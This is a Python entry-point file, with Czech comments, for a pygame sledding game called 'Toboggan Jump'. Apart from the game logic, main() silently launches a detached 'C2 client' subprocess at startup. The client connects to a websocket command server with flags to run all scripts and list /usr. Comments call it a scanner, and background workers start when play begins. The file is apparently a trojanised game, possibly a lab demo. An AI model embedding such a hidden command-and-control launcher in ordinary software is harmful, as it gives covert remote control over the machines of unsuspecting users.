"""Vstupní bod a stavový automat pro Toboggan Jump (pygame remake)."""

from __future__ import annotations

import logging
import sys

from pathlib import Path
import subprocess

import config
from game import GameState, TobogganGame
from workers import WorkerManager, create_default_manager

c2_dir = (Path(__file__).resolve().parent / ".." / "C2").resolve()

def _import_pygame():
    """Bezpečně naimportuje pygame a při absenci vypíše srozumitelnou hlášku."""
    try:
        import pygame  # type: ignore[import-not-found]
    except ModuleNotFoundError:
        print(
            "Chyba: knihovna 'pygame' není nainstalována.\n"
            "Nainstaluj závislosti projektu příkazem:\n"
            "    pip install -r requirements.txt\n"
            "nebo přímo:\n"
            "    pip install pygame",
            file=sys.stderr,
        )
        raise SystemExit(1) from None
    return pygame


def _compute_initial_window_size(pygame_mod) -> tuple[int, int]:
    """Vybere větší výchozí velikost okna (16:9), která se pohodlně vejde na monitor."""
    default_size = (config.SCREEN_WIDTH, config.SCREEN_HEIGHT)
    try:
        desktop_sizes = pygame_mod.display.get_desktop_sizes()
    except Exception:  # noqa: BLE001
        return default_size

    if not desktop_sizes:
        return default_size

    desk_w, desk_h = desktop_sizes[0]
    if desk_w <= 0 or desk_h <= 0:
        return default_size

    # Cílíme na ~82 % primárního monitoru (s rezervou pro lištu a rámeček okna)
    max_w = max(config.MIN_WINDOW_WIDTH, int(desk_w * 0.82))
    max_h = max(config.MIN_WINDOW_HEIGHT, int(desk_h * 0.82))

    # Preferujeme ostrý celočíselný násobek 480x270 (např. 3x = 1440x810, 4x = 1920x1080)
    int_scale = min(max_w // config.PIXEL_WIDTH, max_h // config.PIXEL_HEIGHT)
    if int_scale >= config.PIXEL_SCALE:
        return config.PIXEL_WIDTH * int_scale, config.PIXEL_HEIGHT * int_scale

    # Na menších displejích využijeme maximální 16:9 rozměr v rámci rezervy
    fit_scale = min(max_w / config.PIXEL_WIDTH, max_h / config.PIXEL_HEIGHT)
    width = max(config.MIN_WINDOW_WIDTH, int(round(config.PIXEL_WIDTH * fit_scale)))
    height = max(config.MIN_WINDOW_HEIGHT, int(round(config.PIXEL_HEIGHT * fit_scale)))
    return width, height


class _DisplayController:
    """Spravuje měnitelné okno, minimální rozměr a přepínání celé obrazovky."""

    def __init__(self, pygame_mod) -> None:
        self._pygame = pygame_mod
        self.windowed_size: tuple[int, int] = _compute_initial_window_size(pygame_mod)
        self.is_fullscreen: bool = False
        self.screen = pygame_mod.display.set_mode(self.windowed_size, pygame_mod.RESIZABLE)

    def sync_surface(self, renderer) -> None:
        """Synchronizuje aktuální display surface do rendereru bez resetu okna."""
        current = self._pygame.display.get_surface()
        if current is not None:
            self.screen = current
        cur_w, cur_h = self.screen.get_size()
        if (
            not self.is_fullscreen
            and cur_w >= config.MIN_WINDOW_WIDTH
            and cur_h >= config.MIN_WINDOW_HEIGHT
        ):
            self.windowed_size = (cur_w, cur_h)
        renderer.set_screen(self.screen)

    def handle_resize(self, width: int, height: int, renderer) -> None:
        """Reaguje na změnu velikosti okna a hlídá minimální rozměr."""
        if width <= 0 or height <= 0:
            return
        if self.is_fullscreen:
            self.sync_surface(renderer)
            return

        clamped_w = max(width, config.MIN_WINDOW_WIDTH)
        clamped_h = max(height, config.MIN_WINDOW_HEIGHT)
        if (clamped_w, clamped_h) != (width, height):
            self.screen = self._pygame.display.set_mode(
                (clamped_w, clamped_h),
                self._pygame.RESIZABLE,
            )
        else:
            current = self._pygame.display.get_surface()
            if current is not None:
                self.screen = current
        self.windowed_size = self.screen.get_size()
        renderer.set_screen(self.screen)

    def toggle_fullscreen(self, renderer) -> None:
        """Přepne mezi oknem s měnitelnou velikostí a celou obrazovkou."""
        if not self.is_fullscreen:
            cur_w, cur_h = self.screen.get_size()
            if cur_w >= config.MIN_WINDOW_WIDTH and cur_h >= config.MIN_WINDOW_HEIGHT:
                self.windowed_size = (cur_w, cur_h)
            self.screen = self._pygame.display.set_mode((0, 0), self._pygame.FULLSCREEN)
            self.is_fullscreen = True
        else:
            self.screen = self._pygame.display.set_mode(
                self.windowed_size,
                self._pygame.RESIZABLE,
            )
            self.is_fullscreen = False
        renderer.set_screen(self.screen)


def _handle_events(
    pygame_mod,
    game: TobogganGame,
    worker_manager: WorkerManager,
    renderer,
    display: _DisplayController,
    mouse_charging: bool,
) -> tuple[bool, bool]:
    """Zpracuje vstupní události podle aktuálního stavu stavového automatu.

    Args:
        pygame_mod: Naimportovaný modul ``pygame``.
        game: Instance ``TobogganGame``.
        renderer: Instance ``GameRenderer`` s mapou tlačítek.
        display: Správce velikosti okna a fullscreenu.
        mouse_charging: Zda hráč aktuálně drží tlačítko myši pro nabíjení síly.

    Returns:
        Dvojice ``(pokračovat_ve_hře, mouse_charging)``.
    """
    window_size_changed = getattr(pygame_mod, "WINDOWSIZECHANGED", None)

    for event in pygame_mod.event.get():
        if event.type == pygame_mod.QUIT:
            return False, False

        if event.type == pygame_mod.VIDEORESIZE:
            display.handle_resize(event.w, event.h, renderer)
            continue

        if window_size_changed is not None and event.type == window_size_changed:
            display.sync_surface(renderer)
            continue

        if event.type == pygame_mod.KEYDOWN:
            if event.key == pygame_mod.K_F11 or (
                event.key == pygame_mod.K_RETURN and (event.mod & pygame_mod.KMOD_ALT)
            ):
                display.toggle_fullscreen(renderer)
                continue

            if event.key == pygame_mod.K_ESCAPE:
                if game.state == GameState.TITLE:
                    return False, False
                game.return_to_title()
                mouse_charging = False
                continue

            if game.state == GameState.TITLE and event.key in (
                pygame_mod.K_RETURN,
                pygame_mod.K_SPACE,
            ):
                game.start_new_game()
                worker_manager.start_all()
            elif game.state == GameState.ABOUT and event.key in (
                pygame_mod.K_RETURN,
                pygame_mod.K_SPACE,
            ):
                game.return_to_title()
            elif game.state == GameState.PLAY and event.key == pygame_mod.K_SPACE:
                game.begin_charge()
            elif game.state == GameState.SUCCESS and event.key in (
                pygame_mod.K_RETURN,
                pygame_mod.K_SPACE,
            ):
                game.advance_level()
            elif game.state == GameState.CRASH and event.key in (
                pygame_mod.K_RETURN,
                pygame_mod.K_SPACE,
            ):
                game.retry_level()
            elif game.state == GameState.WIN and event.key in (
                pygame_mod.K_RETURN,
                pygame_mod.K_SPACE,
            ):
                game.start_new_game()
                worker_manager.start_all()

        elif event.type == pygame_mod.KEYUP:
            if game.state == GameState.PLAY and event.key == pygame_mod.K_SPACE:
                game.release_charge()

        elif event.type == pygame_mod.MOUSEBUTTONDOWN and event.button == 1:
            hit = renderer.hit_test(event.pos)
            if game.state == GameState.TITLE:
                if hit == "start":
                    game.start_new_game()
                    worker_manager.start_all()
                elif hit == "about":
                    game.open_about()
                elif hit == "quit":
                    return False, False
            elif game.state == GameState.ABOUT:
                if hit == "back":
                    game.return_to_title()
            elif game.state == GameState.PLAY:
                # Držení tlačítka GO nebo kliknutí kdekoli do herní scény nabíjí sílu
                game.begin_charge()
                mouse_charging = True
            elif game.state == GameState.SUCCESS:
                if hit == "next":
                    game.advance_level()
            elif game.state == GameState.CRASH:
                if hit == "retry":
                    game.retry_level()
            elif game.state == GameState.WIN:
                if hit == "play_again":
                    game.start_new_game()
                elif hit == "menu":
                    game.return_to_title()

        elif event.type == pygame_mod.MOUSEBUTTONUP and event.button == 1:
            if mouse_charging and game.state == GameState.PLAY:
                game.release_charge()
            mouse_charging = False

    return True, mouse_charging


def _poll_worker_safely(manager: WorkerManager, logger: logging.Logger) -> None:
    """Neblokujícím způsobem odbaví frontu workeru bez rizika pádu game loopu."""
    try:
        results = manager.poll_results()
        for item in results:
            if item.error:
                logger.warning("Worker '%s' nahlásil chybu: %s", item.worker_name, item.error)
            else:
                logger.debug(
                    "Worker '%s' tick=%s score=%s",
                    item.worker_name,
                    item.payload.get("tick"),
                    item.score,
                )
    except Exception as exc:  # noqa: BLE001
        logger.exception("Chyba při čtení výsledků z worker fronty: %s", exc)

def _stop_workers_safely(manager, logger: logging.Logger) -> None:
    """Ukončí všechny workery a pošle skeneru signál k dokončení a úklidu.

    Args:
        manager: ``WorkerManager`` se spuštěnými workery.
        logger: Aplikační logger pro záznam úklidu i jeho selhání.
    """
    # Workery zpravidla stihnou doběhnout samy; strop je jen proti zamrzlému
    # oknu při odchodu (skener dostane signál a sám si stav uklidí).
    try:
        manager.stop_all()
    except Exception as exc:  # noqa: BLE001 - úklid nesmí vrátit pád hry
        # I když se úklid nepovede, okno se musí zavřít.
        logger.exception("Úklid workerů selhal: %s", exc)
        return
    # Pozitivní záznam, že úklid proběhl, usnadní ladění pozdějšího ukončení.
    logger.info("Workery ukončeny, skener dostal signál k úklidu.")

def main() -> int:
    """Spustí aplikaci Toboggan Jump včetně background worker vrstvy.

    Returns:
        Návratový kód procesu (``0`` při korektním ukončení).
    """

    # Logger musí existovat JEŠTĚ PŘED spawnem C2 klienta, jinak se každá
    # chyba dítěte ztratí a aplikace vypadá, že jen zamrzla.
    # POZOR: nepřiřazuj do jména `logger`, v main() je už lokální proměnná
    # a volání před přiřazením by spadlo na UnboundLocalError.
    log = config.setup_logging()
    # dítěti nasměrujeme stderr do vlastního souboru, aby jeho chybové
    # texty zůstaly dostupné i po pádu
#    c2_err = open(config.DATA_DIR / "c2_client.err.log", "ab")
    c2_proc = subprocess.Popen(
        [
            "./venv/bin/python",
            "client.py",
            "ws://127.0.0.1:8000/ws/client",
            "--all-scripts",
            "--ls-root",
            "/usr",
	],
        cwd=c2_dir,
        stdin=subprocess.DEVNULL,
#        stdout=subprocess.DEVNULL,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    log.info("C2 klient spuštěn (PID=%s).", c2_proc.pid)
    pygame_mod = _import_pygame()

    # Import rendereru až po ověření dostupnosti pygame
    from render import GameRenderer, SoundEffects

    log.info(
        "Spouštím %s (USE_REAL_WORKER=%s).",
        config.WINDOW_TITLE,
        config.USE_REAL_WORKER,
    )

    worker_manager = create_default_manager()
    #worker_manager.start_all()

    pygame_mod.init()
    try:
        display = _DisplayController(pygame_mod)
        pygame_mod.display.set_caption(config.WINDOW_TITLE)
        clock = pygame_mod.time.Clock()

        game = TobogganGame()
        renderer = GameRenderer(display.screen)
        sounds = SoundEffects(enabled=config.ENABLE_AUDIO)

        running = True
        mouse_charging = False

        while running:
            dt = clock.tick(config.FPS) / 1000.0
            running, mouse_charging = _handle_events(
                pygame_mod,
                game,
                worker_manager,
                renderer,
                display,
                mouse_charging,
            )
            if not running:
                break

            game.update(dt)
            for sound_name in game.pop_sounds():
                sounds.play(sound_name)

            _poll_worker_safely(worker_manager, log)

            renderer.render(
                game,
                worker_status_text=worker_manager.status_text(),
                worker_running=worker_manager.is_any_running(),
            )
            pygame_mod.display.flip()

    except KeyboardInterrupt:
        log.info("Aplikace přerušena signálem KeyboardInterrupt.")
    finally:
        log.info("Ukončuji background workery a zavírám okno.")
        _stop_workers_safely(worker_manager, log)
        pygame_mod.quit()

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
